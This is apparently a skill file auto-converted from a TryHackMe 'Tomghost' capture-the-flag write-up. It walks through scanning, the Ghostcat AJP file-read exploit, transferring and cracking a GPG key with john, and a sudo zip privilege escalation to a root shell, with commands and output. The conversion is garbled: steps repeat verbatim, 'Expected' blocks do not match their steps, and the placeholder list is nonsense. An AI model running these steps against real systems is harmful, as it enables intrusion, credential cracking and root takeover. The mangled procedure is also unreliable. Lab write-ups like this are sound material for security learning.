---
id: challenge-tomghost-fbd31b
name: Tomghost
description: nmap -sC -sV -vv -oN nmap.txt {target_ip} Let's break it down: sC starts nmap with default scripts, and yes! Nmap has an NSE scripting engine. Very cool sV makes nmap enumerate services for their versions vv sets the output to very verbose oN nmap.txt writes a log to nmap.txt Output:
category: web
triggers: [tomghost, general, unknown]
tools: [nmap, gobuster, wget, python, file, john, git]
artifacts: [.txt, .xml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: xnomas-tryhackme-writeups-e47ec5aa29cd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Tomghost

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-tryhackme-writeups-e47ec5aa29cd.json` (`TECH-9A1711B0CDF83612`)
**Source validation:** `imported`

## When to use

- Tomghost
- general
- Unknown

## Steps

### 1. Nmap

nmap -sC -sV -vv -oN nmap.txt {target_ip} Let's break it down: sC starts nmap with default scripts, and yes! Nmap has an NSE scripting engine. Very cool sV makes nmap enumerate services for their versions vv sets the output to very verbose oN nmap.txt writes a log to nmap.txt Output:

**Expected:** PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack ttl 63 OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 f3:c8:9f:0b:6a:c5:fe:95:54:0b:e9:e3:ba:93:db:7c (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDQvC8xe2qKLoPG3vaJagEW2eW4juBu9nJvn53nRjyw7y/0GEWIxE1KqcPXZiL+RKfkKA7RJNTXN2W9kCG8i6JdVWs2x9wD28UtwYxcyo6M9dQ7i2mXlJpTHtSncOoufSA45eqWT4GY+iEaBekWhnxWM+TrFOMNS5bpmUXrjuBR2JtN9a9cqHQ2zGdSlN+jLYi2Z5C7IVqxYb9yw5RBV5+bX7J4dvHNIs3otGDeGJ8oXVhd+aELUN8/C2p5bVqpGk04

### 2. WEB

And we are greeted with a general tomcat page. Whenever I see this I use my tool to scrape the website, and get some generally good info:

**Expected:** $ webctf http://$IP:8080/ ============= COMMENTS ============= ============= SCRIPTS ============= ============= IMAGES ============= sources: -------- [+] 1 : tomcat.png alts: ----- [+] 1 : [tomcat logo] =================== INTERESTING HEADERS ===================

### 3. Gobuster

gobuster dir -u http://$IP:8080/ -w common.txt -t 20 common.txt can be found in the /usr/share/wordlists/ directory on Kali: Time to check out the directories

```bash
/docs (Status: 302)
/examples (Status: 302)
/favicon.ico (Status: 200)
/host-manager (Status: 302)
/manager (Status: 302)
```

### 4. Directories

Let's use my tool again on some of the directories to see if there are hidden comments, javascript etc. Nothing note worthy, so lets look at the /manager and /host-manager directories: /manager: We get an access denied, but we also get some default login credentials Again the same. Now remember one thing. We also had port 8009 with ajp13: Documented artifact:

### 5. Directories (command 2)

Let's use my tool again on some of the directories to see if there are hidden comments, javascript etc. Nothing note worthy, so lets look at the /manager and /host-manager directories: /manager: We get an access denied, but we also get some default login credentials Again the same. Now remember one thing. We also had port 8009 with ajp13: Documented artifact: searchsploit ajp 13 ---------------------------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------------------------- --------------------------------- Apache Tomcat - AJP 'Ghostcat' File Read/Inclusion (Metasploit) | multiple/webapps/49039.rb ---------------------------------------------------------------------- ---------------------------------

### 6. Exploit

Firstly clone the repo over git clone https://github.com/00theway/Ghostcat-CNVD-2020-10487 and then we can use ajpshooter like so:

```bash
./ajpShooter.py http://$IP 8009 /WEB-INF/web.xml read

       _    _         __ _                 _
      /_\  (_)_ __   / _\ |__   ___   ___ | |_ ___ _ __
     //_\\ | | '_ \  \ \| '_ \ / _ \ / _ \| __/ _ \ '__|
    /  _  \| | |_) | _\ \ | | | (_) | (_) | ||  __/ |
    \_/ \_// | .__/  \__/_| |_|\___/ \___/ \__\___|_|
         |__/|_|
                                                00theway,just for test

[<] 200 200
[<] Accept-Ranges: bytes
[<] ETag: W/"1261-1583902632000"
[<] Last-Modified: Wed, 11 Mar 2020 04:57:12 GMT
[<] Content-Type: application/xml
[<] Content-Length: 1261
```

### 7. Exploit (command 2)

Firstly clone the repo over git clone https://github.com/00theway/Ghostcat-CNVD-2020-10487 and then we can use ajpshooter like so: Documented artifact: Welcome to Tomcat Welcome to GhostCat sk*****:R E D A C T E D

### 8. User

Awesome! We are over on the machine, lets have a look around. We have two files: tryhackme.asc and creds.pgp time to get those over to our host:

```bash
python3 -m http.server
wget http://$IP:8000/tryhackme.asc
wget http://$IP:8000/credential.pgp
```

**Expected:** $ gpg --import tryhackme.asc // then input the password $ gpg --output decrypted.txt --decrypt credential.pgp

### 9. User (command 2)

Awesome! We are over on the machine, lets have a look around. We have two files: tryhackme.asc and creds.pgp time to get those over to our host:

```bash
gpg2john tryhackme.asc > hash
john --wordlist=rockyou.txt hash

Using default input encoding: UTF-8
Loaded 1 password hash (gpg, OpenPGP / GnuPG Secret Key [32/64])
Cost 1 (s2k-count) is 65536 for all loaded hashes
Cost 2 (hash algorithm [1:MD5 2:SHA1 3:RIPEMD160 8:SHA256 9:SHA384 10:SHA512 11:SHA224]) is 2 for all loaded hashes
Cost 3 (cipher algorithm [1:IDEA 2:3DES 3:CAST5 4:Blowfish 7:AES128 8:AES192 9:AES256 10:Twofish 11:Camellia128 12:Camellia192 13:Camellia256]) is 9 for all loaded hashes
Will run 3 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
******        (tryhackme)
1g 0:00:00:00 DONE (2021-01-25 14:08) 5.000g/s 5370p/s 5370c/s 5370C/s ******..trisha
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Expected:** $ gpg --import tryhackme.asc // then input the password $ gpg --output decrypted.txt --decrypt credential.pgp

### 10. User (command 3)

Awesome! We are over on the machine, lets have a look around. We have two files: tryhackme.asc and creds.pgp time to get those over to our host:

```bash
cat decrypted.txt
merlin:***************************************************************
```

**Expected:** $ gpg --import tryhackme.asc // then input the password $ gpg --output decrypted.txt --decrypt credential.pgp

### 11. Privesc

I always run a few commands:

```bash
id /dev/null <- look for suid binaries
```

**Expected:** merlin@ubuntu:~$ id uid=1000(merlin) gid=1000(merlin) groups=1000(merlin),4(adm),24(cdrom),30(dip),46(plugdev),114(lpadmin),115(sambashare) merlin@ubuntu:~$ sudo -l Matching Defaults entries for merlin on ubuntu: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User merlin may run the following commands on ubuntu: (root : root) NOPASSWD: /usr/bin/zip merlin@ubuntu:~$

### 12. Privesc (command 2)

I always run a few commands:

```bash
TF=$(mktemp -u)
sudo zip $TF /etc/hosts -T -TT 'sh #'
sudo rm $TF
```

**Expected:** merlin@ubuntu:~$ id uid=1000(merlin) gid=1000(merlin) groups=1000(merlin),4(adm),24(cdrom),30(dip),46(plugdev),114(lpadmin),115(sambashare) merlin@ubuntu:~$ sudo -l Matching Defaults entries for merlin on ubuntu: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User merlin may run the following commands on ubuntu: (root : root) NOPASSWD: /usr/bin/zip merlin@ubuntu:~$

## Placeholders to review

`WEB`, `INF`, `GMT`, `SHA1`, `RIPEMD160`, `SHA256`, `SHA384`, `SHA512`, `SHA224`, `IDEA`, `CAST5`, `AES128`, `AES192`, `AES256`, `DONE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
